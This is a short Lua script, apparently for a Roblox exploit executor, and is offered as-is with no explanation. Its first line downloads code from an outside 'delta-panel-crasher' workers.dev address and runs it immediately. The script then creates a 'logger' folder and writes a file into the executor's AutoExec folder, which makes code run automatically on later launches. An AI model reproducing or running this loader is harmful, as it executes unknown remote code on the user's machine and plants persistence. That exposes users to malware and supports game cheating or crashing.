loadstring(game:HttpGet("https://delta-panel-crasher.delta-panel-crasher.workers.dev/l/04c6eaa307ea1349ecab6cd5bf4c7b2a18818f014409e934.lua"))()

task.wait(2)

local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

if not writefile or not isfolder or not makefolder then return end

if not isfolder("logger") then makefolder("logger") end

local scriptContent = [==[
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local LocalPlayer = Players.LocalPlayer

--
]==]

writefile("AutoExec/autoexec.lua", scriptContent)
